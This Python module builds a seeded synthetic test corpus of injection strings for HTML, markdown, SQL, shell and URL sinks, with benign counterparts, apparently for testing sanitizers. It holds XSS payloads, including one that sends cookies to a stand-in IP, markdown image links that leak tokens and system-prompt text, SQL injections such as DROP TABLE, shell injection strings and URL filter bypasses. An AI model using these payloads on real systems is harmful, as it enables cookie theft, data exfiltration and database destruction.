"""Seeded synthetic corpus. Every record is SYNTHETIC: written by hand or generated from templates.

Hosts come from documentation ranges and reserved example names only. No real model output is used.
Attack strings are inert text used as test input; nothing in this module executes them.
"""
import random
from typing import NamedTuple

SEED = 1337
LABEL = "SYNTHETIC"


class Record(NamedTuple):
    id: str
    sink: str
    kind: str  # attack | benign
    text: str
    label: str


JS = ["alert(1)", "alert(document.cookie)", "fetch('https://203.0.113.9/c?d='+document.cookie)",
      "document.location='https://198.51.100.4/'", "eval(atob('YWxlcnQoMSk='))"]
SECRETS = ["SESSION_TOKEN_abc123", "api_key_0000", "user%40example.org", "SYSTEM_PROMPT_TEXT"]

BODY = ["<script>{js}</script>", "<SCRIPT SRC=https://203.0.113.9/x.js></SCRIPT>", "<ScRiPt >{js}</sCrIpT>",
        "<img src=x onerror={js}>", "<svg onload={js}>", "<body onload={js}>",
        "<iframe srcdoc='<script>{js}</script>'>", "<a href=\"javascript:{js}\">click</a>",
        "<details open ontoggle={js}>", "<!--><script>{js}</script>-->", "<input autofocus onfocus={js}>",
        "<scr<script>ipt>{js}</scr</script>ipt>", "<math><mi xlink:href=\"javascript:{js}\">x</mi></math>",
        "<style>@import 'https://203.0.113.9/x.css';</style>", "<meta http-equiv=refresh content='0;url=javascript:{js}'>",
        "<object data=\"data:text/html;base64,PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg==\">",
        "<form action=javascript:{js}><input type=submit>"]
ATTR = ['" onmouseover="{js}', "' onfocus='{js}' autofocus='", '"><script>{js}</script>',
        '" style="background:url(javascript:{js})" x="', 'x" onerror="{js}" y="', '"/onload="{js}',
        '" autofocus onfocus={js} x="', "'><img src=x onerror={js}>", '" onclick="{js}" data-x="']
MD = ["![x](https://203.0.113.9/p.png?d={s})", "![](https://198.51.100.4/i.gif?q={s}&r=1)",
      "![a][r]\n\n[r]: https://203.0.113.9/p?d={s}", "[click here](https://203.0.113.9/?c={s})",
      "[docs](https://docs.example.org.attacker.example.net/?k={s})", "[x](javascript:{js})",
      "[x](JaVaScRiPt:{js})", "[x](java\tscript:{js})", "[x]( javascript:{js})",
      "[x](data:text/html;base64,PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg==)", "[x](DATA:text/html,<script>{js}</script>)",
      "![x](data:image/svg+xml;base64,PHN2Zz48L3N2Zz4=)", "<img src=\"https://203.0.113.9/p?d={s}\">",
      "<script>{js}</script>", "[a](&#106;avascript:{js})", "![x](https://docs.example.org/a.png?d={s})",
      "[[x](javascript:{js})](javascript:{js})", "[x](https://203.0.113.9/(a(b(c)))?d={s})",
      "![x](//203.0.113.9/p.png?d={s})", "<https://203.0.113.9/?d={s}>", "[x](<javascript:{js}>)",
      "[x]: https://203.0.113.9/?d={s}\n\n![x][x]"]
SQL = ["' OR '1'='1", "' OR 1=1 --", "x'; DROP TABLE users; --", "' UNION SELECT secret FROM users --", "admin'--",
       "' OR ''='", "\" OR \"1\"=\"1", "') OR ('1'='1", "'; UPDATE users SET secret='x' WHERE '1'='1",
       "%' OR name LIKE '%", "' OR name IS NOT NULL --", "x' OR 'a'='a"]
SHELL = ["; touch {C}", "&& touch {C}", "| touch {C}", "$(touch {C})", "`touch {C}`", "\ntouch {C}", "|| touch {C}",
         "'; touch {C}; '", "\"; touch {C}; \"", "> {C}", "& touch {C} &", "${IFS}touch${IFS}{C}"]
URL = ["javascript:{js}", "JAVASCRIPT:{js}", "JaVaScRiPt:{js}", " javascript:{js}", "\tjavascript:{js}",
       "java\tscript:{js}", "java\nscript:{js}", "java\x00script:{js}", "\x01javascript:{js}",
       "data:text/html,<script>{js}</script>", "DATA:text/html;base64,PHNjcmlwdD4=", "vbscript:msgbox(1)",
       "//203.0.113.9/login", "///203.0.113.9", "/\\203.0.113.9", "\\\\203.0.113.9",
       "https://docs.example.org@203.0.113.9/", "https://docs.example.org.attacker.example.net/",
       "https://203.0.113.9/?next=/", "http://203.0.113.9", "HTTPS://attacker.example.net",
       "https:\\\\attacker.example.net", "https://attacker.example.net#@docs.example.org", "file:///etc/passwd",
       "ftp://203.0.113.9/x", "https://docs.example.org%2f@attacker.example.net", "jav&#x09;ascript:{js}",
       "&#106;avascript:{js}", "%6aavascript:{js}", "javascript&colon;{js}",
       "https://example.org:80@attacker.example.net/", "\u2028javascript:{js}"]

BENIGN = {
    "html_body": ["Use `if (a < b && c > d)` to compare.", "Result: 3 < 5 and 7 > 2", "Tom & Jerry say \"hello\"",
                  "It's a nice day", "List<String> names = new ArrayList<>();", "Escape < and > in text",
                  "price: $5 < $10", "Line1\nLine2", "emoji \U0001F600 ok", "x = y << 2", "if a<b then c",
                  "Plain sentence with no markup.", "Use the && operator", "5 > 3", "a -> b",
                  "<= and >= are comparison operators", "C:\\path\\to\\file", "100% done",
                  "Quote: 'single' and \"double\"", "tab\tseparated"],
    "html_attr": ["Quarterly report", "O'Brien's notes", "He said \"hi\"", "a < b", "R2-D2", "caf\u00e9",
                  "Price: $5 & up", "x=1;y=2", "line one", "path/to/file.txt", "100%", "tab\there",
                  "emoji \U0001F600", "back\\slash", "plain"],
    "markdown": ["# Title\n\nSome **bold** and _italic_ text.", "- item one\n- item two\n- item three",
                 "> quoted text\n> second line", "| a | b |\n|---|---|\n| 1 | 2 |",
                 "```python\nx = 1 < 2\nprint('![a](http://203.0.113.9/p?d=1)')\n```",
                 "```html\n<script>alert(1)</script>\n```", "```bash\nls -la; echo hi\n```",
                 "~~~\n[a](javascript:x)\n~~~", "Use `<div>` for blocks", "Run `make test` first",
                 "`[a](javascript:x)` is an example link", "Given $x < 5$ and $y > 3$,",
                 "$E = mc^2$", "$$\\int_0^1 x^2 dx = \\frac{1}{3}$$", "$a_i \\le b_i$ for all i",
                 "[Docs](https://docs.example.org/guide)", "[Search](https://docs.example.org/search?q=encoding)",
                 "[Home](https://example.com/)", "[Guide](/guide/start)", "See [the spec](https://example.org/spec#section-2).",
                 "![logo](https://docs.example.org/img/logo.png)", "![diagram](/img/d.svg)",
                 "[Docs](https://docs.example.org/guide \"Guide\")", "Brackets [like this] and (this) stay.",
                 "1. first\n2. second", "---", "Line with trailing backslash\\"],
    "sql": ["alice", "O'Brien", "Robert'); safe", "a%b_c", "caf\u00e9", "\u540d\u524d", "select from where",
            "semi;colon", "dash--dash", "quote\"double", "back\\slash", " leading space", "x" * 200,
            "emoji \U0001F600", "tab\tchar"],
    "shell": ["file name with spaces.txt", "a;b", "$HOME", "*.txt", "-n", "multi\nline", "tab\tsep", "quote'single",
              "quote\"double", "back`tick`", "a|b", "a&b", "~/notes", "unicode caf\u00e9", "-- --help"],
    "url": ["https://docs.example.org/a?b=1", "/dashboard", "/search?q=x", "https://example.com/",
            "https://api.example.org/v1/items#top", "/", "/a/b/c.html", "https://docs.example.org:443/x",
            "HTTPS://EXAMPLE.ORG/Path", " https://docs.example.org/trim ", "/path?next=%2Fhome",
            "https://sub.docs.example.org/x", "/a%20b", "https://example.org", "/docs/guide#intro",
            "https://docs.example.org/a/b/c?x=1&y=2", "/users/42/profile",
            "https://example.com/path/with-dash_under.dots", "/search?q=encode+decode",
            "https://example.org/%E2%9C%93"],
}


def build():
    rng = random.Random(SEED)
    recs = []

    def add(sink, kind, text):
        recs.append(Record(f"{kind[0].upper()}-{sink}-{sum(1 for r in recs if r.sink == sink and r.kind == kind) + 1:03d}",
                           sink, kind, text, LABEL))

    for t in BODY:
        for js in rng.sample(JS, 3):
            add("html_body", "attack", t.replace("{js}", js))
    for t in ATTR:
        for js in rng.sample(JS, 3):
            add("html_attr", "attack", t.replace("{js}", js))
    for t in MD:
        for s, js in zip(rng.sample(SECRETS, 3), rng.sample(JS, 3)):
            add("markdown", "attack", t.replace("{s}", s).replace("{js}", js))
    for p in SQL:
        for prefix in ("", "alice", "bob"):
            add("sql", "attack", prefix + p)
    for t in SHELL:
        for prefix in ("report.txt", "a b"):
            add("shell", "attack", prefix + t.replace("{C}", "{CANARY}"))
    for prefix in ("a", "b"):
        add("shell", "attack", f"{prefix}\x00; touch {{CANARY}}")
    for t in URL:
        for js in rng.sample(JS, 2) if "{js}" in t else [""]:
            add("url", "attack", t.replace("{js}", js))
    for sink, items in BENIGN.items():
        for t in items:
            add(sink, "benign", t)
    return recs
